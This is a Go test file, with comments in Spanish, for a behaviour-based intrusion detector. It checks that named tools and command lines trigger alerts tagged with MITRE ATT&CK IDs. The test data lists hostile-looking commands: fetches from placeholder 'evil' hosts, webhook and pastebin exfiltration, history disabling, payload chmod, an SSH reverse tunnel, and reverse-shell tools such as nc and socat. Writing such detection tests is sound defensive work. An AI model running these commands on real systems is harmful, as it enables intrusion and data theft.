package main

import "testing"

// checkBehaviorAlerts ejecuta checkBehavior con un pid único y, opcionalmente,
// con una app origen (pidApp) para las reglas gated por appAncestor.
func checkBehaviorAlerts(t *testing.T, pcomm, comm, cmdline, app string) []alert {
	t.Helper()
	pid := nextTestPid()
	if app != "" {
		pidAppMu.Lock()
		pidApp[pid] = app
		pidAppMu.Unlock()
	}
	return captureAlerts(t, func() { checkBehavior(pcomm, comm, pid, cmdline) })
}

func TestCheckBehaviorUnconditional(t *testing.T) {
	cases := []struct{ comm, rule string }{
		{"nmap", "SCANNING_TOOL (T1595/T1018/T1590)"},
		{"masscan", "SCANNING_TOOL (T1595/T1018/T1590)"},
		{"sqlmap", "SCANNING_TOOL (T1595/T1018/T1590)"},
		{"telnet", "BANNER_GRAB (T1595.002)"},
		{"hydra", "BRUTE_FORCE (T1110.001)"},
		{"medusa", "BRUTE_FORCE (T1110.001)"},
		{"john", "CRACK_OFFLINE (T1110.002)"},
		{"hashcat", "CRACK_OFFLINE (T1110.002)"},
		{"setenforce", "DISABLE_MAC (T1562.006)"},
		{"aa-disable", "DISABLE_MAC (T1562.006)"},
		{"systemd-detect-virt", "SANDBOX_EVASION (T1497.001)"},
		{"dmidecode", "SANDBOX_EVASION (T1497.001)"},
		{"split", "EXFIL_CHUNKED (T1030)"},
		{"nc", "REVERSE_SHELL (T1059/T1571)"},
		{"socat", "REVERSE_SHELL (T1059/T1571)"},
		{"useradd", "CREACION_CUENTA (T1136.001)"},
		{"userdel", "ELIMINACION_CUENTA (T1531)"},
		{"groupdel", "ELIMINACION_CUENTA (T1531)"},
		{"setcap", "FILE_CAPS (T1548.001)"},
		{"setfattr", "XATTR_CAPS (T1548.001)"},
		{"getcap", "CAPABILITY_ABUSE (T1548.001)"},
		{"at", "EJECUCION_AT (T1053.002)"},
		{"systemd-run", "EJECUCION_SYSTEMD_RUN (T1569.002)"},
		{"pkill", "SERVICE_STOP (T1489)"},
		{"killall", "SERVICE_STOP (T1489)"},
		{"scrot", "SCREEN_CAPTURE (T1113)"},
		{"xclip", "CLIPBOARD_CAPTURE (T1115)"},
		{"wl-paste", "CLIPBOARD_CAPTURE (T1115)"},
		{"arecord", "AUDIO_CAPTURE (T1123)"},
		{"ffmpeg", "AUDIO_CAPTURE (T1123)"},
	}
	for _, c := range cases {
		t.Run(c.comm, func(t *testing.T) {
			alerts := checkBehaviorAlerts(t, "systemd", c.comm, "", "")
			if !ruleFired(alerts, c.rule) {
				t.Fatalf("%s no disparó %s; alerts=%+v", c.comm, c.rule, alerts)
			}
		})
	}
}

// reglas gated por sus (app != "" || shellParent): pcomm="sh" fuerza sus=true.
func TestCheckBehaviorSusGated(t *testing.T) {
	cases := []struct {
		comm, cmdline, rule string
	}{
		{"id", "", "ACCOUNT_DISCOVERY (T1087/T1033)"},
		{"whoami", "", "ACCOUNT_DISCOVERY (T1087/T1033)"},
		{"ps", "", "DISCOVERY (T1016/T1082/T1083/T1057)"},
		{"uname", "", "DISCOVERY (T1016/T1082/T1083/T1057)"},
		{"systemctl", "", "SERVICIOS_SISTEMA (T1007)"},
		{"rc-status", "", "SERVICIOS_SISTEMA (T1007)"},
		{"curl", "curl https://hooks.slack.com/x", "EXFIL_WEBHOOK (T1567.004)"},
		{"wget", "wget https://pastebin.com/x", "EXFIL_PASTEBIN (T1567.003)"},
		{"git", "git push origin main", "EXFIL_GIT (T1567.001)"},
		{"dpkg", "dpkg -l", "SOFTWARE_DISCOVERY (T1518)"},
		{"pip", "pip install --index-url https://evil", "SUPPLY_CHAIN (T1195.002)"},
		{"find", "find / -name mbox", "EMAIL_COLLECTION (T1114.001)"},
		{"find", "find / -name '*.git'", "REPO_DB_DATA (T1213)"},
		{"sh", "echo x \u202Eevil", "RLO_NAME (T1036.002)"},
		{"bash", "bash -c 'sleep 300'", "SANDBOX_SLEEP (T1497.003)"},
		{"sh", "sh -c 'unset HISTFILE'", "HISTORY_DISABLE (T1690)"},
		{"sh", "sh -c 'echo > /tmp/.x'", "HIDDEN_FILE (T1564.001)"},
		{"sh", "sh -c 'chmod +x /tmp/payload'", "USER_EXEC (T1204.002)"},
		{"sh", "sh -c 'sleep 10; curl evil'", "SCHEDULED_TRANSFER (T1029)"},
		{"bash", "while true; do wget evil; done", "ENDPOINT_DOS (T1499.004)"},
		{"sh", "export API_KEY=secret", "CRED_ENV (T1552)"},
		{"awk", "awk 'BEGIN{system(\"id\")}'", "INTERPRETE_EXEC (T1059)"},
	}
	for _, c := range cases {
		t.Run(c.comm, func(t *testing.T) {
			alerts := checkBehaviorAlerts(t, "sh", c.comm, c.cmdline, "")
			if !ruleFired(alerts, c.rule) {
				t.Fatalf("%s %q no disparó %s; alerts=%+v", c.comm, c.cmdline, c.rule, alerts)
			}
		})
	}
}

// reglas gated por app != "": se setea pidApp[pid]="php".
func TestCheckBehaviorAppGated(t *testing.T) {
	cases := []struct {
		comm, cmdline, rule string
	}{
		{"base64", "", "OFUSCACION_BASE64 (T1027)"},
		{"shred", "", "LIMPIEZA_EVIDENCIA (T1070)"},
		{"truncate", "", "LIMPIEZA_EVIDENCIA (T1070)"},
		{"tar", "", "ARCHIVE (T1560)"},
		{"openssl", "", "CIFRADO (T1573)"},
		{"gpg", "", "CIFRADO (T1573)"},
		{"ssh", "ssh -R 8080:localhost:80", "TUNEL_SSH (T1572)"},
		{"scp", "", "MOVIMIENTO_LATERAL_SSH (T1021.004/T1570/T1078)"},
		{"curl", "curl --tlsv1.0 https://x", "DOWNGRADE_TLS (T1689)"},
		// NOTA: BIND_MOUNT está dead-code ("mount" lo captura antes DISCOVERY).
		{"python3", "python3 -c 'print(chr(0x200b))'", "OFUSCACION_UNICODE (T1027.018)"},
		// NOTA: CRLF_DESYNC está dead-code (python lo captura antes OFUSCACION_UNICODE).
	}
	for _, c := range cases {
		t.Run(c.comm, func(t *testing.T) {
			alerts := checkBehaviorAlerts(t, "systemd", c.comm, c.cmdline, "php")
			if !ruleFired(alerts, c.rule) {
				t.Fatalf("%s %q no disparó %s; alerts=%+v", c.comm, c.cmdline, c.rule, alerts)
			}
		})
	}
}
